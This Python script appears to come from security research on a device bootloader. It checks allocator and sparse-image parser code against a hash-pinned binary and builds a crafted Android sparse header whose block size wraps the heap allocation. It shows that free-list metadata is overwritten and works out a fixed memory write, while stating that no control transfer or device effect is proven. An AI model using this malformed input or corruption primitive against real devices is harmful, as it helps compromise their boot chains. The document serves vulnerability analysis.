#!/usr/bin/env python3
"""Pin the sparse-size allocator wrap and post-parser free-list side effect.

Host-only. This verifies shipped bytes and exact arithmetic for the current heap
placement. It does not establish physical control transfer or authorize a device
probe.
"""
from __future__ import annotations

import hashlib
import json
import struct
from pathlib import Path

BASE = 0x41E00000
MASK = 0xFFFFFFFF
LK = Path("../rea-analysis/lidar2022-lk-payload.bin")
OUT = Path(__file__).with_name("generated") / "lidar-sparse-allocator-metadata-retarget.json"
LK_SHA256 = "6d71f9b522bf2954f3a57137c9f5e0a8fad081dd3e618ee36b280d820cb13e01"

SPARSE_BLOCK = 0x41E50FE8
LOWER_HOLE_END = 0x41E5F1E0
SPARSE_RETURN = 0x41E51000
DRAM_EDGE = 0x45000000
HEAP_MAGIC = 0x48454150


def cut(blob: bytes, start: int, end: int) -> bytes:
    return blob[start - BASE : end - BASE]


def require(blob: bytes, start: int, end: int, expected_hex: str, label: str) -> None:
    actual = cut(blob, start, end)
    expected = bytes.fromhex(expected_hex)
    assert actual == expected, f"{label}: {actual.hex()} != {expected.hex()}"


def alloc_request(block_size: int) -> int:
    return ((block_size + 0x3F) & MASK) & ~0x3F


def allocator_block(request: int, alignment: int = 0x40) -> int:
    # Exact unsigned-32-bit arithmetic at 0x41e1e9b8..0x41e1e9d0.
    value = (request + 0xC) & MASK
    value = value if value > 0xB else 0xC
    value = (value + 3) & MASK
    value &= ~3
    if alignment:
        value = (value + max(alignment, 0x10)) & MASK
    return value


def parser_candidate() -> bytes:
    # Android sparse header followed by one zero-block DONT_CARE chunk.
    # The shipped parser's span product and final block count are both zero.
    return struct.pack(
        "<IHHHHIIIIHHII",
        0xED26FF3A,
        1,
        0,
        28,
        12,
        0xFFFFFF81,
        0,
        1,
        0,
        0xCAC3,
        0,
        0,
        12,
    )


def main() -> None:
    blob = LK.read_bytes()
    assert hashlib.sha256(blob).hexdigest() == LK_SHA256

    # Sparse allocation, DONT_CARE dispatch, final count check, and common free.
    require(blob, 0x41E1E1F2, 0x41E1E204,
            "e16840203f3121f03f0100f0e5ff834688b1", "sparse memalign request")
    require(blob, 0x41E1E288, 0x41E1E298,
            "1100000059000000a7ffffffe3000000", "chunk jump table")
    require(blob, 0x41E1E22E, 0x41E1E244,
            "0e98294600f0d1fa76682e44079d0135079535463e46", "DONT_CARE path")
    require(blob, 0x41E1E396, 0x41E1E3C2,
            "254829462269784400f01bfa2469a54202d021487844eee721487844fef7cffd584611b0bde8f04f00f024bf",
            "final count check and common free")

    # memalign thunk and allocator arithmetic/split/metadata stores.
    require(blob, 0x41E1F1CA, 0x41E1F1D4,
            "034608461946fff7ecbb", "memalign argument swap")
    require(blob, 0x41E1E9B8, 0x41E1E9D2,
            "0c300b288cbf04460c24033424f0030419b10f2998bf10273c44", "allocator size arithmetic")
    require(blob, 0x41E1E9EC, 0x41E1EA76,
            "ee680835ae4243d0b168a1423ed373683068ab4214bf98464ff00008186004f10c003268814253604ff00003736033601bd93019091bfff7c1ffb460b8f1000f09d0d8f8003080e80801d8f800406060c8f8000009e0a84658f8082980e82400d8f808506860c8f80800b16806f10c0527b107f1ff3c7f4265443d400c4a45f8086c45f8041c45f80c2c",
            "allocator first-fit split and return metadata")
    require(blob, 0x41E1EA9C, 0x41E1EAA0, "50414548", "allocator magic literal")

    # free() reconstructs block/size from return-8/-4, then sorted insertion
    # dereferences the next link of the corrupted trailing free node.
    require(blob, 0x41E1EAA8, 0x41E1EAD0,
            "38b50546c0b10d4b7b441b681a681c460132012a1a6001d1faf780eb15e90300fff76efffff726ff",
            "free metadata recovery and insertion call")
    require(blob, 0x41E1E91C, 0x41E1E94E,
            "204a10b57a44d36802f10804a3420ad0984206d21a6880e80c0019684860186007e05b68f2e7916880e80a00916848609060",
            "address-ordered free-list insertion")

    # Exhaustive boundary classes relevant to the two distinct unsigned wraps.
    classes = [
        (0xFFFFFF41, 0xFFFFFF80, 0xFFFFFF80, 0xFFFFFFCC),
        (0xFFFFFF81, 0xFFFFFFC0, 0xFFFFFFC0, 0x0000000C),
        (0xFFFFFFC1, 0xFFFFFFFF, 0x00000000, 0x0000004C),
    ]
    for lo, hi, expected_request, expected_block in classes:
        for block_size in (lo, hi):
            request = alloc_request(block_size)
            block = allocator_block(request)
            assert request == expected_request
            assert block == expected_block

    candidate = parser_candidate()
    assert len(candidate) == 40
    fields = struct.unpack("<IHHHHIIIIHHII", candidate)
    assert fields[5:9] == (0xFFFFFF81, 0, 1, 0)
    assert fields[9:] == (0xCAC3, 0, 0, 12)
    assert ((fields[5] * fields[6]) & 0xFFFFFFFFFFFFFFFF) == 0
    assert fields[6] == fields[11] == 0

    block_size = fields[5]
    request = alloc_request(block_size)
    allocated_block_size = allocator_block(request)
    assert request == 0xFFFFFFC0
    assert allocated_block_size == 0xC

    original_hole_size = LOWER_HOLE_END - SPARSE_BLOCK
    trailing = SPARSE_BLOCK + allocated_block_size
    returned = (SPARSE_BLOCK + 0xC + 0x3F) & ~0x3F
    assert original_hole_size == 0xE1F8
    assert trailing == 0x41E50FF4
    assert returned == SPARSE_RETURN

    # Split first creates a valid trailing free node at SPARSE_BLOCK+0xc. The
    # aligned-return metadata then aliases all three words of that same node.
    aliases = {
        "trailing_next": returned - 0xC,
        "trailing_prev": returned - 0x8,
        "trailing_size": returned - 0x4,
    }
    assert aliases == {
        "trailing_next": trailing,
        "trailing_prev": trailing + 4,
        "trailing_size": trailing + 8,
    }
    overwritten = {
        aliases["trailing_next"]: HEAP_MAGIC,
        aliases["trailing_prev"]: SPARSE_BLOCK,
        aliases["trailing_size"]: allocated_block_size,
    }

    # With this first-fit state the corrupted trailing node remains the first
    # free-list node. free(returned) inserts the lower backing block before it:
    # ldr r2,[r3] obtains HEAP_MAGIC and str r0,[r2,#4] targets magic+4.
    fixed_write_target = (HEAP_MAGIC + 4) & MASK
    fixed_write_value = SPARSE_BLOCK
    assert fixed_write_target == 0x48454154
    assert fixed_write_target > DRAM_EDGE

    report = {
        "classification": "host-only shipped-byte and exact-u32 allocator verification",
        "lk_sha256": LK_SHA256,
        "candidate_sparse_fields": {
            "blk_sz": hex(block_size),
            "total_blks": 0,
            "total_chunks": 1,
            "chunk_type": "0xcac3 (DONT_CARE)",
            "chunk_sz": 0,
            "chunk_total_sz": 12,
            "ram_fill_bytes": 0,
            "storage_callback_bytes": 0,
            "reaches_common_free_statically": True,
        },
        "allocator_wrap_classes": [
            {
                "blk_sz_range": [hex(lo), hex(hi)],
                "aligned_request": hex(req),
                "allocator_block_size": hex(size),
            }
            for lo, hi, req, size in classes
        ],
        "exact_current_placement": {
            "original_hole": [hex(SPARSE_BLOCK), hex(LOWER_HOLE_END)],
            "original_hole_size": hex(original_hole_size),
            "allocated_block": [hex(SPARSE_BLOCK), hex(trailing)],
            "allocated_block_size": hex(allocated_block_size),
            "aligned_return": hex(returned),
            "trailing_free_node": hex(trailing),
            "metadata_aliases": {hex(k): hex(v) for k, v in overwritten.items()},
        },
        "post_parser_free_effect": {
            "recovered_backing_block": hex(SPARSE_BLOCK),
            "recovered_block_size": hex(allocated_block_size),
            "corrupted_next_link": hex(HEAP_MAGIC),
            "first_derived_write_target": hex(fixed_write_target),
            "first_derived_write_value": hex(fixed_write_value),
            "target_above_known_dram_edge": True,
            "physical_mapping_or_fault_observed": False,
        },
        "bounded_conclusion": (
            "The normal FILL fields remain tied, but a distinct allocator-arithmetic retarget exists. "
            "For blk_sz 0xffffff81..0xffffffc0 the parser requests 0xffffffc0 bytes while the "
            "allocator's later alignment addition wraps its internal block size to 0xc. A zero-block "
            "DONT_CARE chunk performs neither RAM FILL nor storage callback and can reach the common "
            "free. At the verified current first-fit placement, aligned-return metadata overwrites the "
            "new trailing free node; free then derives a fixed write of 0x41e50fe8 to 0x48454154. "
            "This is verified allocator-metadata consumption, not a proved control-transfer mechanism: "
            "the target is fixed and above the known DRAM edge, and no physical mapping/fault behavior "
            "has been observed."
        ),
        "physical_execution_proved": False,
        "device_probe_justified": False,
    }
    OUT.parent.mkdir(parents=True, exist_ok=True)
    OUT.write_text(json.dumps(report, indent=2) + "\n")
    print(f"LIDAR_SPARSE_ALLOCATOR_METADATA_RETARGET_PASS report={OUT}")


if __name__ == "__main__":
    main()
